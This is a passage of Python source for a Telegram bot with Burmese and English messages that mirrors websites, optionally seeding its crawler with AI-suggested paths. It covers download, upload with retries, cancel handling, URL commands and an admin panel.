                        f"🤖 *AI: hidden paths ရှာနေပါတယ်...*\n🔗 `{sanitize_log_url(url)}`",
                        parse_mode='Markdown', reply_markup=cancel_kb
                    )
                    ai_paths = await _ai_get_hidden_paths(url)
                except Exception as e:
                    logger.warning("AI hidden paths error: %s", e)

            files, error, stats, size_mb = await asyncio.to_thread(
                download_website, url, full_site, use_js, mp, ma, sync_cb, resume_mode,
                cancel_event.is_set,   # ← cancel_check
                ai_paths               # ← AI seed paths
            )
        except Exception as e:
            prog.cancel()
            err_name = type(e).__name__
            err_hint = {
                "ConnectionError":  "🌐 ဆာဗာနဲ့ ချိတ်ဆက်မရပါ",
                "TimeoutError":     "⏱️ Response timeout ဖြစ်သွားတယ်",
                "SSLError":         "🔒 SSL certificate ပြဿနာ",
                "TooManyRedirects": "🔄 Redirect loop ဖြစ်နေတယ်",
            }.get(err_name, f"⚠️ {err_name}")
            await msg.edit_text(
                f"❌ *Download မအောင်မြင်ဘူး*\n\n"
                f"{err_hint}\n\n"
                f"▸ ဆက်လုပ်ဖို့: `/resume {url}`\n"
                f"▸ JS site ဆိုရင်: `/jsdownload {url}`",
                parse_mode='Markdown'
            )
            async with db_lock:
                db3 = _load_db_sync()
                u3  = get_user(db3, uid)
                log_download(u3, url, 0, "error")
                _save_db_sync(db3)
            _cancel_flags.pop(uid, None)
            return

    prog.cancel()
    _cancel_flags.pop(uid, None)   # download finished — remove flag

    # Check if cancelled during download
    if cancel_event.is_set():
        await msg.edit_text("🛑 Download ကို cancel လုပ်ပြီးပါပြီ")
        return

    if error:
        await msg.edit_text(f"❌ {error}"); return

    is_split = len(files) > 1
    await msg.edit_text(
        f"📤 Upload နေပါတယ်...\n💾 {size_mb:.1f} MB"
        + (f" → {len(files)} parts" if is_split else ""),
        parse_mode='Markdown'
    )

    try:
        for i, fpath in enumerate(files):
            part_label = f" (Part {i+1}/{len(files)})" if is_split else ""
            cap = (
                f"{'✅' if i==len(files)-1 else '📦'} *Done{part_label}*\n"
                f"🔗 `{sanitize_log_url(url)}`\n"
                f"📄 {stats['pages']}p | 📦 {stats['assets']}a | 💾 {size_mb:.1f}MB"
            )
            # ── RetryAfter-aware upload (3 attempts) ──────
            for attempt in range(3):
                try:
                    with open(fpath, 'rb') as f:
                        await context.bot.send_document(
                            chat_id=update.effective_chat.id,
                            document=f, filename=os.path.basename(fpath),
                            caption=cap, parse_mode='Markdown'
                        )
                    break  # success
                except RetryAfter as e:
                    wait = e.retry_after + 2
                    logger.warning("Upload RetryAfter: waiting %ds", wait)
                    await asyncio.sleep(wait)
                except Exception:
                    if attempt == 2:
                        raise
                    await asyncio.sleep(3)

            os.remove(fpath)
            await asyncio.sleep(1)

        join_hint = (
            "\n\n*Combine လုပ်နည်း:*\n```\ncat *.part*.zip > full.zip\n```"
        ) if is_split else ""

        await msg.edit_text(f"✅ ပြီးပါပြီ 🎉{join_hint}", parse_mode='Markdown')

        async with db_lock:
            db4 = _load_db_sync()
            u4  = get_user(db4, uid)
            log_download(u4, url, size_mb, "success")
            _save_db_sync(db4)

    except RetryAfter as e:
        await msg.edit_text(f"❌ Telegram flood limit — `{e.retry_after}s` နောက်မှ ထပ်ကြိုးစားပါ")
    except Exception as e:
        await msg.edit_text(f"❌ Upload error: {type(e).__name__}")


# ── Command wrappers ──────────────────────────────

async def cmd_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/cancel — Download ချက်ချင်း ရပ်ဆိုင်းမည်"""
    uid = update.effective_user.id
    event = _cancel_flags.get(uid)
    if event and not event.is_set():
        event.set()
        await update.effective_message.reply_text(
            "🛑 *Download ချက်ချင်း ရပ်ဆိုင်းနေပါတယ်...*",
            parse_mode='Markdown'
        )
    else:
        await update.effective_message.reply_text(
            "ℹ️ Cancel လုပ်စရာ Download မရှိပါ\n"
            "`/download`, `/fullsite` စသည်ဖြင့် download ကနဦးစပါ",
            parse_mode='Markdown'
        )


async def cancel_dl_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """🛑 ရပ်မည် inline button callback"""
    query  = update.callback_query
    caller = query.from_user.id

    try:
        target_uid = int(query.data.split("_")[-1])
    except (ValueError, IndexError):
        await query.answer("⚠️ Invalid callback", show_alert=True)
        return

    # မိမိ download ကိုသာ cancel လုပ်ခွင့်ပြုမည်
    if caller != target_uid and caller not in ADMIN_IDS:
        await query.answer("⛔ မိမိ download ကိုသာ ရပ်ဆိုင်းနိုင်ပါတယ်", show_alert=True)
        return

    event = _cancel_flags.get(target_uid)
    if event and not event.is_set():
        event.set()
        await query.answer("🛑 Cancel လုပ်နေပါတယ်...", show_alert=False)
        try:
            await query.edit_message_reply_markup(reply_markup=None)
        except BadRequest:
            pass
    else:
        await query.answer("ℹ️ ရပ်ဆိုင်းစရာ Download မရှိတော့ပါ", show_alert=True)


async def cmd_download(u, c):
    if not await check_force_join(u, c): return
    if not c.args: return await u.message.reply_text("Usage: `/download <url>`", parse_mode='Markdown')
    url = c.args[0] if c.args[0].startswith('http') else 'https://'+c.args[0]
    await enqueue_download(u, c, url, False, False)

async def cmd_fullsite(u, c):
    if not await check_force_join(u, c): return
    if not c.args: return await u.message.reply_text("Usage: `/fullsite <url>`", parse_mode='Markdown')
    url = c.args[0] if c.args[0].startswith('http') else 'https://'+c.args[0]
    await enqueue_download(u, c, url, True, False)

async def cmd_jsdownload(u, c):
    if not await check_force_join(u, c): return
    if not c.args: return await u.message.reply_text("Usage: `/jsdownload <url>`", parse_mode='Markdown')
    url = c.args[0] if c.args[0].startswith('http') else 'https://'+c.args[0]
    await enqueue_download(u, c, url, False, True)

async def cmd_jsfullsite(u, c):
    if not await check_force_join(u, c): return
    if not c.args: return await u.message.reply_text("Usage: `/jsfullsite <url>`", parse_mode='Markdown')
    url = c.args[0] if c.args[0].startswith('http') else 'https://'+c.args[0]
    await enqueue_download(u, c, url, True, True)

async def cmd_resume(u, c):
    if not await check_force_join(u, c): return
    if not c.args: return await u.message.reply_text("Usage: `/resume <url>`", parse_mode='Markdown')
    url   = c.args[0] if c.args[0].startswith('http') else 'https://'+c.args[0]
    state = load_resume(url)
    if not state["visited"] and not state["downloaded"]:
        await u.message.reply_text("⚠️ Resume state မတွေ့ပါ — `/download` ကနေ အသစ်ကနေ စပါ", parse_mode='Markdown')
        return
    await u.message.reply_text(
        f"♻️ Resume: `{len(state['visited'])}` pages, `{len(state['downloaded'])}` assets done",
        parse_mode='Markdown'
    )
    await enqueue_download(u, c, url, True, False, resume_mode=True)


# ══════════════════════════════════════════════════
# 👑  ADMIN COMMANDS
# ══════════════════════════════════════════════════

async def _send_admin_panel(target, db: dict):
    bot_on    = db["settings"]["bot_enabled"]
    today     = str(date.today())
    tu        = len(db["users"])
    tdl       = sum(u.get("total_downloads",0) for u in db["users"].values())
    banned_n  = sum(1 for u in db["users"].values() if u.get("banned"))
    today_dl  = sum(u["count_today"] for u in db["users"].values() if u.get("last_date")==today)
    kb = [
        [
            InlineKeyboardButton("👥 Users",   callback_data="adm_users"),
            InlineKeyboardButton("📊 Stats",   callback_data="adm_stats"),
        ],
        [
            InlineKeyboardButton("⚙️ Settings", callback_data="adm_settings"),
            InlineKeyboardButton(
                "🔴 Bot OFF" if bot_on else "🟢 Bot ON",
                callback_data="adm_toggle_bot"
            ),
        ],
        [InlineKeyboardButton("📜 Downloads Log", callback_data="adm_log")]
    ]
    text = (
        f"👑 *Admin Panel v17.0*\n\n"
        f"👥 Users: `{tu}` | 🚫 Banned: `{banned_n}`\n"
        f"📦 Total: `{tdl}` | Today: `{today_dl}`\n"
        f"Bot: {'🟢 ON' if bot_on else '🔴 OFF'}\n"
        f"⚡ Concurrent: `{MAX_WORKERS}` | Limit: `{db['settings']['global_daily_limit']}`\n"
        f"🔒 SSRF/Traversal/RateLimit: ✅\n"
        f"JS: {'✅' if PUPPETEER_OK else '❌'}"
    )
    markup = InlineKeyboardMarkup(kb)
    try:
        if hasattr(target, 'edit_message_text'):
            await target.edit_message_text(text, reply_markup=markup, parse_mode='Markdown')
        else:
            await target.reply_text(text, reply_markup=markup, parse_mode='Markdown')
    except BadRequest: pass

